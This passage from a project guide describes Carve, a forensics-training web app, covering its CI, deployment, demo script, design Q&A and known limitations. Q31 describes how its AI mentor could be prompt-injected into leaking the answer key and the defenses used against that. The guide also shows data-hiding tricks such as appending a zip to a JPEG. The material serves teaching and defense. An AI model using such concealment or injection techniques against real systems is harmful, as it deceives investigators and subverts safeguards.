`scripts/gen-images.ts` builds each case with `buildImage(c.label, c.ops)`. Without arguments it writes `public/cases/<id>.img` and prints the size and a 16-hex-digit SHA-256 prefix; with `--check` it compares each committed file byte for byte and prints `PASS insider: 262144 bytes, sha adf1a2b434e0988b` (and `8e7e4820a588e9bb` for ransomware, `9f77d76082c4b04e` for fraud), exiting 1 on any drift or a missing file. Any other argument prints usage and exits 2.

Why it exists as its own step: `loadCase`, and therefore every scoring, self-check and command test, builds the image from the ops in memory, so those tests pass even when the committed file is stale. If someone edits a case and forgets `gen:images`, the browser is served the old image, whose bytes no longer match the server's answer key, and the case silently breaks. The "shipped images" test in `src/cases/index.test.ts` reads each committed `.img` and compares it byte for byte with a fresh `buildImage`, so `bun test` also fails on a stale image today. The dedicated step still earns its place: it runs first, names the case and both hashes, and fails with a message that says exactly what to do. `buildImage` is deterministic, which is what makes a byte comparison meaningful.

### CI (`.github/workflows/ci.yml`)

On every push and pull request, one `ubuntu-latest` job with `permissions: contents: read` and `concurrency: ci-<ref>` (`cancel-in-progress: true`, so superseded runs are cancelled):

1. `actions/checkout@v5`
2. `oven-sh/setup-bun@v2`
3. `bun install --frozen-lockfile`
4. `bun run check:images`
5. `bun run check` = `oxlint`, `tsc -b --force` (app and node configs), `tsc -p functions/tsconfig.json --noEmit` (Workers types over `functions`, `src/cases`, `src/fs`, `src/score.ts`), `bun test`, and `tsc -b && vite build`

Test files are excluded from `tsconfig.app.json` and from the functions config because `bun:test` and Node types are not available there, so the build ignores them.


---

## 17. Deployment and operations

### Build

`bun run build` runs `tsc -b` (type-checks the app and `vite.config.ts`) and `vite build`, producing `dist/`: `index.html`, one hashed JS bundle and CSS file under `assets/`, the fonts, and everything from `public/` copied verbatim (`_headers`, `favicon.svg`, `cases/*.img`). The full local gate is `bun run check` (lint, both typechecks, tests, build); run `bun run check:images` too if any case changed.

### Deploy

`bun run deploy` = `wrangler pages deploy --branch main --commit-dirty=true`.

- It uploads `dist` (`pages_build_output_dir` in `wrangler.jsonc`) to the Pages project named there (`carve-forensics`) and compiles `functions/` into the project's Functions. `--branch main` makes it a production deployment; `--commit-dirty=true` suppresses the uncommitted-changes warning.
- It does **not** build. Always build (or `check`) first.
- `wrangler` is not in `devDependencies`, so it must be installed globally (or run through `bunx wrangler`) and logged in (`wrangler login`).
- Production URL: https://carve-forensics.pages.dev.

### The Pages project and why it moved

The first Pages project was called `carve`, but `carve` was already taken as a `pages.dev` subdomain, so Cloudflare gave it the random `carve-a3h` suffix. The new project `carve-forensics` gets the plain name. It binds the **same** `LEADERBOARD` KV namespace and AI binding from `wrangler.jsonc`, so the leaderboard and the hint counters carried over. The old `carve-a3h.pages.dev` now serves only a `_redirects` file that 301-redirects every path to the same path on the new host, so existing links keep working. Keep the old project deployed for as long as old links matter; deleting it breaks the redirect. (The old project's `_redirects` is not in this repository.)

### Bindings and configuration (`wrangler.jsonc`)

| Setting | Value | Notes |
|---|---|---|
| `name` | `carve-forensics` | Pages project |
| `pages_build_output_dir` | `dist` | |
| `compatibility_date` | `2026-06-01` | local wrangler supports up to 2026-06-02 |
| `ai` | `{ binding: "AI", remote: true }` | Workers AI; `remote` means local dev also calls the real service |
| `kv_namespaces` | `LEADERBOARD` → `66667302e4b44fe1b612fa0224bc055d` | leaderboard, counters, spend, rate limits |
| `vars.MENTOR_MODEL` | `z-ai/glm-5.3-flash` | OpenRouter model id |
| `vars.MENTOR_DAILY_USD` | `"1"` | daily OpenRouter budget in USD |
| `observability.enabled` | `true` | Workers Logs for the functions |
| Secret `OPENROUTER_API` | (set out of band) | never in the repo |

To change the model or the budget, edit `vars` and redeploy.

### Secrets and rotating the OpenRouter key

```sh
wrangler pages secret put OPENROUTER_API --project-name carve-forensics   # paste the new key at the prompt
wrangler pages secret list --project-name carve-forensics                  # confirm it exists (values are never shown)
bun run build && bun run deploy                                            # a new deployment picks up the new value
```

Then ask the mentor one question on the live site and check the logs for `mentor_answer` with `via: "openrouter"` (not `mentor_fallback`), and only then revoke the old key in OpenRouter. Give the key a hard credit limit in OpenRouter; the code's comments rely on that as the real backstop, since the KV budget can undercount under concurrency. Never paste the key into a chat, an issue or shell history. For local work the key lives in `.dev.vars` (gitignored) as `OPENROUTER_API=...`.

If the key is missing or invalid the mentor keeps working on Workers AI (`mentor_openrouter_unconfigured` or `mentor_openrouter_4xx` followed by `mentor_fallback`).

### Monitoring

- **Logs:** with observability enabled, function logs appear in the Cloudflare dashboard (Workers & Pages → `carve-forensics` → Functions / logs). Live tail: `wrangler pages deployment tail --project-name carve-forensics`.
- **What to watch:** `mentor_budget_exhausted` and `mentor_fallback` (with `reason`: `budget`, `openrouter` or `unconfigured`); `mentor_openrouter_429` / `_5xx` / `_error`; `mentor_answer` (`cost`, `estimated`, `attempt`); `lb_case_unavailable` (a case failed to build on the server, a release blocker); `lb_write_failed`; `rl_kv_error` and `*_count_failed` (KV trouble, failing open); `hint_out_of_order` and `lb_invalid` (clients misbehaving).
- **Spend today:** read the `spend:<YYYY-MM-DD>` key, e.g. `wrangler kv key get "spend:2026-11-28" --namespace-id 66667302e4b44fe1b612fa0224bc055d --remote`.
- **Reset a leaderboard:** delete `lb:<caseId>` the same way (`wrangler kv key delete "lb:insider" ... --remote`).
- **Rollback:** the Pages dashboard keeps previous deployments and can roll back to one (`wrangler pages deployment list --project-name carve-forensics` lists them).

### Changing a case safely

1. Edit `src/cases/<id>.ts` (keep ops in a sensible allocation order).
2. `bun run gen:images` and commit the changed `public/cases/<id>.img`.
3. `bun test` and `bun run check:images`.
4. Build and deploy.
5. `/cases/*` is served with `max-age=0, must-revalidate`, so returning visitors revalidate and get the new image on their next case open.

---

## 18. A 5-minute live demo script

### Before you go on

- **Penalty carry-over.** Hint and mentor counters are per case, per public IP, per UTC day, and every Results screen requests a debrief, which counts as one mentor call. If you rehearsed a case earlier the same UTC day from the same network, the live run of that case will lose 2 points per earlier debrief or question and 5 per hint. Either rehearse on another network, rehearse a different case, wait until after UTC midnight (05:30 IST), or be ready to explain it (it is a nice proof that help is counted on the server).
- Do not press "Post score" live unless you are ready to explain why the posted score can be 2 lower than the one shown (the debrief that just ran is counted; see section 20).
- Browser window at least 1024 px wide; zoom so the terminal is readable from the back; open https://carve-forensics.pages.dev.
- Have the paste blocks below in a text editor (multi-line paste runs each line in order).
- In a local terminal, have `xxd` ready for the downloaded image.
- Fallback if the network fails: `bun run dev` locally (everything works, the mentor is stubbed).

### The script

**0:00 to 0:30, Home.**
Say: "Carve is a forensics trainer where every case is a real disk image. The panel on the right is not a screenshot: it is live output from case 1's image, parsed in your browser. Those are deleted inodes, and that picture is a screenshot recovered from one of them."
Do: point at the preview, then click **Start first case**.

**0:30 to 0:45, The Resignation brief.**
Say: "Daniel resigned and joined a competitor, who then used exact renewal dates and floor pricing. HR says he cleaned up his laptop."

**0:45 to 1:35, Find the deleted history.** Type:

```text
ls -la /home/dreyes
fls -r -d /
icat 19
cat /recovered/19_.bash_history
date -d @1741906990
```

Say: "`ls` only walks live directory entries, so it looks clean. `fls` reads the inode table, which still remembers five deleted files and their parent directories. The deleted history shows him zipping the client list, uploading it to dropshare.io with curl, screenshotting the result and deleting everything. Bash wrote epoch lines because `HISTTIMEFORMAT` is set; that one is 23:03:10 UTC."

**1:35 to 2:15, Recover and tag the rest.** Paste:

```text
tag /recovered/19_.bash_history
icat 17
icat 20
icat 21
unzip -l /recovered/20_q3_clients.zip
tag /recovered/17_Crestline_Offer.pdf
tag /recovered/20_q3_clients.zip
tag /recovered/21_Screenshot_2025-03-13_23-04-40.jpg
tag /home/dreyes/Documents/resignation_letter.docx
```

Say: "Pasted lines run in order through one queue. Note the zip's entry times: February and January. Zip stores local wall-clock times of the source files, not when the zip was made. That is a classic trap." Click `21_Screenshot...jpg` under /recovered to show it in the viewer and the highlighted JPEG magic in the hex pane.

**2:15 to 3:00, Build the timeline.**
Do: open the **Evidence** tab; drag into order: offer, resignation, zip, history, screenshot. Pick times: offer, letter, zip and screenshot use `$SI Created (B)`; history uses the `history: curl ...` line.
Say: "Each card is identified by its SHA-256. Scoring checks the time is within a minute **and** that it came from the right field. The history file's own birth time is 55 seconds from the truth, close enough to fool a tolerance check, but it is the wrong field, so it earns nothing."
Do: **Submit findings**.

**3:00 to 3:30, Results.**
Say: "Grading happened on the server: the browser never had the answer key, only the image. Here is the true timeline, where each correct time comes from, and the mentor's debrief of what I did."
Point at the parts (40/25/25/10) and the time-source lines.

**3:30 to 4:30, Backdated highlights.** Click **All cases**, open **Backdated**, type:

```text
istat 16
carve /home/kvance/Pictures/receipt.jpg
unzip -p /recovered/receipt.jpg.embedded_0.zip bank_details.txt
icat 17
exif /recovered/17_IMG_2291.jpg
```

Say: "The invoice claims January in $STANDARD_INFORMATION, but the $FILE_NAME birth time, which timestomping tools don't touch, says 2 April: the indicator fires. This receipt is too big for a 200 by 140 image because a zip is appended after the JPEG end marker: it holds the shell company's bank details. And the photo's DateTimeOriginal says 19:48, but that is local BST; GPS time is always UTC, 18:48, in the office car park, after he claims he went home."

**4:30 to 5:00, Prove it is real.**
Do: click the `HFA-LT-0388.img` download button; in a local terminal run `xxd HFA-LT-0388.img | head -3`.
Say: "The first bytes are `CARVEFS1`, then the geometry and the volume label. Every byte you saw came from this file, replayed from a script of filesystem operations. The answer key is computed on the server by the same reader and carver, so it can't drift from the image, and it never leaves the server until you submit."


---

## 19. Likely questions, with answers

### Realism and design

**1. Is this a real filesystem or a simulation dressed up as one?**
It is a real on-disk format, just a small one I designed. The image has a superblock, a block bitmap, a 64-slot inode table of 128-byte records and directory blocks, all little-endian, and every command parses those bytes. Deleting a file removes its directory entry and clears its bitmap bits; the inode and data stay. Nothing in the trainee's path reads a JSON answer. You can download the `.img` and see `CARVEFS1` at offset 0.

**2. Why not use real ext4 or NTFS images?**
Three reasons. Size and control: a real NTFS or ext4 image is megabytes and full of structure irrelevant to the lesson, while a 256 KiB CarveFS image contains exactly the artifacts each case needs. Determinism: the builder replays a script byte for byte, so CI can prove the shipped image matches its case script and the answer key can be computed from the same bytes. Teaching: CarveFS deliberately combines ext-style inodes and block pointers with NTFS's $SI and $FN timestamps, so one case can teach deleted-inode recovery and timestomp detection together. The honest cost is that skills transfer at the concept level, not tool-for-tool.

**3. Why does an "ext-like" filesystem have $STANDARD_INFORMATION and $FILE_NAME?**
Because the most important timestamp lesson, catching a forged timestamp, depends on having a second copy the forger did not touch. On NTFS, user-mode tools can rewrite $SI but $FN is maintained by the filesystem, so $SI earlier than $FN is a strong indicator. CarveFS stores both in each inode (`fnB`, `fnM` at offsets 24 and 28) and `istat` prints them in two labelled blocks.

**4. How are deleted files' paths reconstructed if their directory entries are gone?**
Each inode stores its own name (48 bytes at offset 36) and its parent inode number (offset 2), like NTFS's $FILE_NAME attribute. `fls` lists, under each live directory, the deleted inodes whose parent is that directory, and `Disk.path()` walks the parent chain to the root. If an ancestor had no name the path would start `$OrphanFiles/`, as in The Sleuth Kit.

**5. What is the difference between `delete` and `wipe`?**
`delete` is a normal unlink: entry gone, bits freed, inode flagged deleted but intact, so `icat` works. `wipe` does the same unlink and then zeroes all 128 bytes of the inode, so there is no metadata left at all; the data blocks are free but untouched, and only signature carving finds them. Locked Ledger's exfil zip and Backdated's audit notice are wiped. Real-world analogue: ext3 and ext4 zero block pointers on delete, which is why carving matters on Linux.

**6. How do partial overwrites happen?**
The default allocator is next-fit: new files go after the last allocation, so deleted data survives. A write with `reuse: true` is first-fit from block 18, so it lands on the first freed run. In Locked Ledger, `syslog.1` (848 bytes) is written first-fit after the attack and takes blocks 21 and 22, which used to be the deleted `auth.log`'s first two blocks. `istat 4` names the new owner of each block, `fls` marks the file `(realloc)`, and `icat` warns "2 of 4 blocks were reallocated". Because only 848 bytes were written, the end of block 22 still holds old log text: slack space, which `strings` shows.

**7. What is timestomping and how does Carve detect it?**
Rewriting a file's timestamps to hide when it was really created or modified. The `stomp` op sets the $SI B, M and A times. `istat` flags "TIMESTOMP INDICATOR" when `btime < fnBtime` or `mtime < fnBtime`: a file cannot have been created or modified before the filesystem first recorded it. In Backdated, the forged invoice claims 10 January while $FN says 2 April 18:05; the genuine invoice next to it has all six times in agreement. Real-world caveat: some legitimate operations (extracting an archive or copying while preserving times) also produce M earlier than $FN B, which is why it is an "indicator" and you corroborate it (here with `core.xml` and the shell history).

**8. Why is the history file's own timestamp "wrong" for the upload?**
Bash writes the history file when the shell exits, so its M time (23:08:05) is the exit time and its B time (23:02:15) is when the file was first created. The time of a specific command is the `#epoch` line written above it because `HISTTIMEFORMAT` is set in `.bashrc`. That distinction is the point of the item, and the scorer enforces it.

**9. Why does a zip's internal time not tell you when the zip was made?**
Each entry stores the source file's modification time as a DOS date and time: local wall clock, no timezone, 2-second resolution. In The Resignation the entries say February and January because that is when the CSVs were last edited; the zip itself was born at 23:02:15. In Locked Ledger the manifest entry is useful precisely because the dropper wrote the manifest seconds before zipping it, and the server clock is UTC.

**10. Explain the EXIF timezone trap.**
DateTimeOriginal is the camera's local wall clock with no zone; OffsetTimeOriginal, when present, gives the offset; GPSDateStamp plus GPSTimeStamp come from the satellites and are always UTC. In Backdated the photo says 19:48:10 with offset +01:00 (BST), and GPS says 18:48:10 UTC. If you take DateTimeOriginal as UTC you are an hour late, which is exactly what the dropdown tempts you to do because it shows the raw wall clock.

**11. How does carving work, and what are its limits?**
Headers are checked at the start of every unallocated block (`FF D8 FF`, `%PDF-`, `PK 03 04`), and the carver reads forward to the first footer (`FF D9`, `%%EOF`, or the EOCD plus its comment length), within 64 KiB. Embedded carving checks every byte after the host file's own structure. Limits: it assumes the file is contiguous (always true in CarveFS, often false on real disks), the first footer wins, only three formats, and carved files have no name or timestamps. That last point is taught explicitly.

**12. How did you hide a zip in a JPEG, and why can't a viewer see it?**
The way people do it in real life: `cat image.jpg vault.zip > receipt.jpg`, which is literally in the suspect's history. JPEG decoders stop at the EOI marker `FF D9`, so trailing bytes are ignored; zip readers find the archive from its end-of-central-directory record. `carve <file>` skips the JPEG's own extent and finds `PK 03 04` at offset 2935. The tell is size: 3,398 bytes for a 200×140 receipt.

**13. Are the file formats real?**
Yes, written from scratch: stored ZIPs with CRC-32, local headers, central directory and EOCD; JPEG with an EXIF APP1 containing a little-endian TIFF block with IFD0, Exif and GPS IFDs; DOCX as a zip with `[Content_Types].xml`, `docProps/core.xml` and `word/document.xml`; PDF 1.4 with a correct cross-reference table. The base JPEG pixels are real images made with ImageMagick. The DOCX is minimal (it has no `_rels/.rels`), so treat it as a forensic specimen rather than something to open in Word.

**14. Why write your own ZIP, EXIF and PDF code instead of using libraries?**
Determinism (the same bytes every build, so `check:images` is meaningful), Workers compatibility (the server imports the same code), size (no dependencies), and control: the traps depend on exact semantics, such as DOS local times, GPS UTC versus local DateTimeOriginal, and data after EOI.

### Integrity and anti-cheating

**15. How do you know the answer key matches the image?**
The key is not written by hand. `loadCase` builds the image from the case ops and computes each evidence item's SHA-256 by running the same code the trainee runs, chosen by its locator: `Disk.read` for `{path}`, `carveUnallocated` for `{carve}`, `carveEmbedded` for `{embedded}`. If a locator finds nothing it throws. A separate check proves the committed image is byte-identical to a fresh build, and the self-check test proves a perfect submission built from dropdown candidates scores exactly 100 in every case.

**16. Can a trainee cheat by reading the JavaScript bundle?**
The bundle contains the case briefs and the scoring weights, not the key. Ops, evidence, decoys and hints live only in `src/cases/*.ts`, which only the server and tests import; the browser imports `meta.ts` and `public.ts`. I grepped the current production bundle for hint text, decoy explanations and evidence times: no matches. The images contain every file, but not which ones are evidence or when the events happened.

**17. Then can't someone just submit an empty run and read the answers off the debrief?**
Yes. The debrief is the teaching moment, so after a submission the result includes every evidence item's label, event, true time and time source. A second attempt can then be perfect. The leaderboard keeps one best row per name and does not distinguish first attempts, so it is a practice leaderboard, not a proctored exam. The fix would be per-run tokens that record only a first attempt, or parameterised cases that change names and times per run (section 20).

**18. Can someone fake a score by editing the request?**
Not the grading. The server re-validates the body, ignores the client's hint and question counts in favour of its own KV counters, drops unknown hashes, and runs `score()` itself. To earn recovery points you must send the SHA-256 of the real recovered bytes, which means recovering them. You can post under any name, because there are no accounts.

**19. Why identify evidence by SHA-256 instead of path or filename?**
Because deleted and carved files have no live path, and carved files have no name at all. Hashing content makes scoring independent of how you recovered it (`icat` and `carve` of the same bytes are the same item), mirrors how real case files identify exhibits, and prevents claiming a file you did not actually extract.

**20. How are hint penalties enforced?**
Hints are served by `/api/hint`, one at a time and strictly in order: asking for an index above the counter is a 409 that reports the counter (the client then catches up in order), the next index bumps `hints:<caseId>:<ip>:<day>` before the text goes out, and re-reading an index you already paid for is free so a restored session is not charged twice. The leaderboard reads that counter and ignores the client's number. Mentor questions are counted the same way in `usage:<caseId>:<ip>:<day>`, but only once a question has actually been answered, and never for the automatic debrief.

**21. What happens when a whole room shares one IP, like at a hackathon?**
They share the help counters for a case on a given UTC day, so one person's hints can count against another person's grade on the same case. It is a known limitation of keying by IP without accounts; the fix is a signed per-run session id issued when a case starts.

### Scoring

**22. Why these weights: 40, 25, 25, 10?**
Recovery is the core CS-01 requirement ("scores how much they recovered correctly"), so it carries the most. Timeline reconstruction has two separate skills, ordering events and reading the right clock, so each gets 25. Precision, 10, rewards judgment: not every deleted or hidden file is evidence. All weights live in `W` in one file, used by the UI copy, the server and the tests.

**23. Why score order by pairs instead of exact positions?**
Pairwise concordance (Kendall-style) gives partial credit proportional to how wrong you are: one adjacent swap loses exactly 1 of 10 pairs, a full reversal loses all 10. Exact-position scoring would punish a single early mistake by shifting everything after it. A pair only counts when both items were recovered and placed, and every pair stays in the denominator, so you cannot get perfect order points by ordering two items.

**24. Why require the right field as well as the right time?**
Because a ±60 s window alone does not discriminate: several wrong fields sit within a second of the truth. The deleted Resignation history's birth time is 55 s from the upload time, but it is the wrong clock. The case's time-source prose names the fields that are acceptable, and the label of the dropdown entry you picked must be one of them.

**25. Isn't a hand-typed time a loophole for the field check?**
A typed time names no field, so it skips the field check, but it must still be within 60 s of the truth. That is deliberate: three items can only be timed by reading content (a log line, a PDF line, or converting BST zip times), and typing is a positive act of reading. Typing a candidate's value by hand to dodge the field rule only helps if that value is already right.

**26. Why both a precision ratio and a flat decoy penalty?**
The ratio alone costs one decoy under 2 points when all 5 items are found, not enough to stop blind tagging. The flat −3 on top makes spraying net negative: tagging all evidence plus all three decoys scores 37 against 50 for evidence only. Tests pin both numbers.

**27. Can you tag everything and win?**
No for decoys, which are placed exactly where a sprayer would look (deleted files, hidden files, ordinary photos) and each cost 3 points plus precision. Yes for neutral files: a hash that is neither evidence nor a decoy is ignored, so tagging it is free. That is a known gap; a small per-tag cost for unknown hashes would close it.

**28. What does a typical good run score?**
With all five items, one ordering swap, one wrong field, one decoy, one hint and two questions: 40 + 22.5 + 20 + 8.33 − 3 − 9 = 78.83, shown as 79 ("Solid analyst"). A clean perfect run is 100.

### Backend, AI and operations

**29. How much does the AI mentor cost and how is it capped?**
About $0.0002 per question on `z-ai/glm-5.3-flash` via OpenRouter, with reasoning set to minimal and excluded and `max_tokens` capped at 450 for guidance and 600 for debriefs. Each call's `usage.cost` is added to `spend:<date>` in KV; at `MENTOR_DAILY_USD` (default $1) it stops calling OpenRouter. Per-IP limits are 20 a minute and 200 a day, and the OpenRouter key itself should carry a credit limit as the hard backstop.

**30. What happens if OpenRouter is down or the budget is spent?**
It retries once on 429 or 5xx after 600 ms, then falls back to Workers AI (`@cf/meta/llama-3.3-70b-instruct-fp8-fast`) on the `AI` binding, which is free. The answer is marked `degraded` and the UI says it is on the fallback model. If that also fails the client shows a friendly message and suggests a written hint.

**31. The mentor knows the answer key. Can it be prompt-injected into leaking it?**
It can be asked for the answer, by design, and that costs 2 points per question. Injection is made harder: client text only appears in user messages, fenced and labelled as data; "answer key" is scrubbed from client strings so a forged block in command output cannot look like the real one; the client's assistant turns are discarded; and which evidence is "already found" is computed on the server from hashes, not taken from the client.

**32. Why Cloudflare Pages, Functions and KV?**
Static files and serverless functions on one origin (so the CSP can be `connect-src 'self'`), a global edge, a free tier, and the Workers runtime has WebCrypto, so the same `sha256()` and the same reader, carver and scorer run on both sides. KV is enough for a top-20 list and counters with TTLs.

**33. KV is eventually consistent. Are there race conditions?**
Yes, and the code says so: the leaderboard is a read-modify-write on one key, so two simultaneous posts can drop a row; counters can undercount by one under concurrency, which only ever favours the trainee; rate limits are per isolate plus KV and admit more than the nominal limit across isolates. None of that matters at hackathon scale; a Durable Object per case would make them exact.

**34. Why are the case images committed binaries instead of built in CI?**
The browser is served the committed image, and the committed image is what the key must match. Committing it makes deployment trivial and makes drift visible: `check:images` regenerates each image in memory and fails on any byte difference. Building in the deploy pipeline would also work, but committing keeps `bun run dev`, tests and production on the same bytes.

**35. Why is `check:images` a separate CI step from the tests?**
Because the scoring, self-check and command tests build the image from the ops in memory, so they pass even if the committed file is stale, and a stale image would ship a case that does not match its own brief or key. The image check runs before everything else in CI and says exactly which case drifted. (Since a later test in `src/cases/index.test.ts` also byte-compares the committed images, `bun test` now catches it too; the project docs still describe the older situation.)

**36. What does the dev server do without the real backend?**
A Vite plugin (`carveDevApi`) serves `/api/*` in dev with the real `loadCase` and `score()`, an in-memory leaderboard and in-memory hint sequencing, so dev and production grade identically. Differences: penalties use the client's counts, rate limits are global rather than per IP, and the mentor returns a stub. `wrangler pages dev --port 8788` runs the real functions.

### Product and engineering

**37. Is the terminal a real shell? Is it safe?**
It is a command dispatcher written in TypeScript over the `Disk` reader: 22 commands, quoted arguments, no pipes, redirects, globs or variables, and nothing that touches the host. It runs in the browser. xterm.js provides a real terminal emulator for the feel, history, completion and copy and paste.

**38. Why does clicking in the explorer type into the terminal?**
So the GUI always teaches the command-line equivalent. Clicking a deleted file runs `istat <n>`, "recover" runs `icat <n>`, "tag" runs `tag <path>`; the command appears at the prompt as if typed and goes through the same queue. A beginner can click and learn the commands at the same time.

**39. How would you add a new case?**
Write `src/cases/<id>.ts`: spread its `CASE_META` entry (added to `meta.ts`), then `ops` in allocation order, five `evidence` items with locators, truth times, time-source prose and "why", three decoys and the hints; add it to `CASES`. Run `bun run gen:images`, then `bun test`: the self-check will fail until a perfect submission scores 100 and every truth second is reachable (or explicitly opted out), and you add the item to the test tables.

**40. What was the hardest part?**
Making the scoring both fair and resistant to gaming. Recovery by hash was easy; timestamps were not, because a tolerance window lets wrong fields through and some correct answers are not fields at all. The solution, mapping both the board label and the case's prose to field codes and letting typed times through, came with tests that pin each case's perfect source and a deliberately wrong-but-close field.

**41. Does it work on mobile? Is it accessible?**
The workspace needs at least 1024 px: a terminal, explorer and hex viewer side by side. Below that it shows a notice and hides the workspace from keyboard and screen readers. Accessibility work includes xterm's screen-reader mode, live regions for tagging and mentor answers, proper tab and tree semantics, labelled icon buttons, keyboard drag-and-drop with announcements, visible focus rings and reduced-motion support.

**42. What happens if I close the tab?**
The evidence board, the hints revealed (with their text), the answered-question count, start time and the last 20 mentor turns persist in `localStorage` under `carve:<caseId>` for up to 6 hours (older sessions are discarded because the server rejects runs longer than 6 hours). Recovered files and terminal history are in memory only, so re-run `icat` or `carve` to view them again; tagged items stay on the board.

**43. How realistic are the cases?**
The mechanisms are realistic: unlink semantics, inode reuse, partial overwrite, slack, timestomping, EXIF timezones, appended-data steganography, double-extortion ransomware staging, a brute-force pattern in `auth.log` format. The scale is not: each image holds about twenty files, and the suspects leave unusually tidy shell histories. That is intentional for a trainer: one artifact per lesson.

**44. Could an LLM generate cases?**
It could draft stories, but every case must be verifiable: the self-check proves each key is recoverable and a perfect run scores 100. A future case generator would emit ops from parameters (names, times, IPs) and rely on the same tests, which also solves answer sharing.


---

## 20. Known limitations and future work

### Bugs found while writing this guide, and what happened to them

The first draft of this guide, and two code reviews run alongside it, listed these problems. Most are fixed on `main`:

| Issue | Status |
|---|---|
| The automatic debrief was charged as a mentor question, so every posted score was 2 below the one on screen (a perfect run posted as 98); failed calls were charged too | **Fixed**: only answered, non-debrief questions bump `usage:` (`functions/api/mentor.ts`, tested in `src/functions.test.ts`) |
| Tagging or removing evidence rebuilt the terminal: screen, cwd and `/recovered` were wiped | **Fixed**: the Workspace `ctx` depends on the disk only |
| Every typed command was printed twice | **Fixed** in `Terminal.tsx` |
| Tab, Shift+Tab and Ctrl chords were pulled into the terminal (tabs and Submit unreachable by keyboard) | **Fixed**: focus is only pulled for printable keys |
| Double-clicking "Reveal hint" charged twice and locked hints; restores refetched every hint in parallel and lost them when the server's counter was behind | **Fixed**: in-flight guard, hint text saved with the session, 409 with `seen` and in-order catch-up |
| The debrief summary sent to the mentor had "wrong field" and "time wrong" swapped | **Fixed** in `Results.tsx` |
| The manual UTC time could only be pasted, not typed | **Fixed**: the field keeps a draft while focused |
| Leaderboard names lost combining marks; emoji-only names became "grade only"; runs below the top 20 got no message; KV read errors were non-JSON 500s | **Fixed**: `cleanName()`, a 400 for empty names, `recorded: false` below the top 20, guarded reads |
| `fls -rd /` ignored the bundled flags; `fls <file>` printed garbage; `icat 17 /recovered/x` saved `/recovered//recovered/x`; junk numeric flags printed NaN | **Fixed** in `src/term/commands.ts`, with tests |
| `unzip -l` on a JPEG with an appended zip printed an empty listing | **Fixed**: reported as not a zip; `carve <file>` extracts it |
| The mentor's answer key named the history file by its script alias `old-history` | **Fixed**: `howToGet()` names the real inode and path |
| The mentor question count stopped at 20 (the chat length) | **Fixed**: a separate `asked` counter |
| Case images were cached `immutable` for a year under unversioned URLs | **Fixed**: `max-age=0, must-revalidate` |
| The builder's reuse writes moved the next-fit cursor; `access`/`stomp` on a missing path wrote inode 0 | **Fixed** (images byte-identical), with tests |
| Stale comments (`mentor.ts`, `fixtures.ts`, `commands.test.ts`, a duplicate in `score.ts`), the unused `overwritten` map in `Explorer`, "built in your browser" and "Building image" copy, "e.g. icat 4" in the brief | **Fixed** |
| README, CLAUDE.md and `ci.yml` said `bun test` cannot catch a stale image | **Fixed**: they now name the shipped-images test |

Still open:

| # | Issue | Effect | Suggested fix |
|---|---|---|---|
| 1 | Help counters are per case, per IP and per UTC day, not per run | People behind one IP (a classroom, a judging room) share hint and question penalties; a Retry still carries the earlier run's help (the Retry confirm now says so) | A signed run token issued at case start, used as the counter key |
| 2 | Ops are not strictly chronological in two cases (The Resignation writes the full history at 23:08:05 before the 23:07:50 deletes; Backdated writes the history at 19:20:10 before the 19:20:05 wipe) | Harmless (times are explicit), but `CLAUDE.md` asks for chronological/allocation order | Reorder, then regenerate images |
| 3 | No automated bundle-leak check | A future import mistake could ship the key unnoticed | A CI step that greps `dist/assets/*.js` for every hint, decoy "why" and truth ISO string |
| 4 | The production OpenRouter key returns `401 User not found` (checked 2026-11-28) | The mentor answers from the Workers AI fallback, more basically | `wrangler pages secret put OPENROUTER_API --project-name carve-forensics` with a working key |

### Design limits (deliberate trade-offs)

- **The key is revealed after a submission.** The debrief shows every item's label, event, true time and time source, so a retry can be perfect. Fine for practice, not for an exam.
- **Neutral files are free to tag.** Only evidence and decoys count towards precision.
- **No accounts.** Leaderboard names are unauthenticated; a name keeps only its best run.
- **KV is eventually consistent** and the code uses read-modify-write: leaderboard rows can be dropped by simultaneous posts, counters can undercount by one, rate limits are soft. Durable Objects would make them exact.
- **CarveFS is small and simplified:** 256 KiB, 63 usable inodes, 22 direct pointers (files up to 11,264 B), no indirect blocks, no journal, no rename. Deleted directory entries are removed rather than left behind in the directory block (real ext keeps them reachable via record lengths, which is another recovery route). The ext/NTFS timestamp hybrid is a teaching choice. `stomp` leaves the $SI change time alone. The reader uses compiled-in geometry instead of the superblock's fields.
- **Carver assumptions:** contiguous files, block-aligned headers, first footer wins, 64 KiB maximum, JPEG/PDF/ZIP only.
- **Minimal formats:** the DOCX lacks `_rels/.rels`; the EXIF reader knows a dozen tags; PDFs are uncompressed; there is no PNG, SQLite, event log or browser history.
- **The shell has no pipes, redirects, globs or regular expressions**; short flags can be bundled (`-la`, `-rd`), long options do not exist.
- **Three hand-written, deterministic cases**, so answers can be shared.
- **Desktop only** (1024 px and up).
- **The mentor will give the answer if asked**, at 2 points a question, and the Workers AI fallback answers less well.
- **The dev shim** grades with the client's hint and question counts, unlike production.
- **Recovered files are not persisted** across reloads.

### Future work

1. Per-run session tokens: fix counter sharing and retries in one change, and allow "first attempt only" leaderboards.
2. Parameterised case generation: the same incident shapes with randomised names, IPs, times and inode layout per run, validated by the existing self-check, which also defeats answer sharing.
3. More artifacts: PNG and GIF carving, fragmented files (to teach why carving fails), SQLite browser history, an event-log-like format, a change journal, LNK-style recent-file artifacts, USB connection logs.
4. Export a case as a real ext2 or FAT image so trainees can continue in Autopsy or The Sleuth Kit.
5. An instructor view: cohort results per item, common wrong fields, time spent.
6. CI guards: the bundle-leak grep. (The posted-equals-submitted check now exists in `src/functions.test.ts`.)
7. Durable Objects for the leaderboard and counters; optional sign-in.
8. A small per-tag cost for neutral files, if precision should also teach restraint beyond decoys.
9. A narrow-screen layout (stacked panels) for tablets.

---

## 21. Glossary

| Term | Meaning |
|---|---|
| Allocation (next-fit, first-fit) | How a filesystem picks blocks for new data. Next-fit continues after the last allocation (Carve's default, so deleted data survives); first-fit takes the first free run (`reuse: true`, so it overwrites deleted data) |
| Answer key | Per case: the SHA-256 and truth time of each evidence item and the SHA-256 of each decoy, computed by `loadCase`. Server only |
| APP1 | The JPEG marker segment (`FF E1`) that holds EXIF |
| Bitmap (block bitmap) | One bit per block: allocated or free. Freeing bits is what makes deleted data "unallocated" |
| Block | The unit of allocation; 512 bytes in CarveFS |
| Carving | Recovering files from raw bytes by their signatures, without metadata (foremost, PhotoRec style) |
| Central directory / EOCD | The index at the end of a ZIP file; EOCD (end of central directory, `PK 05 06`) locates it |
| CRC-32 | The checksum ZIP stores per entry |
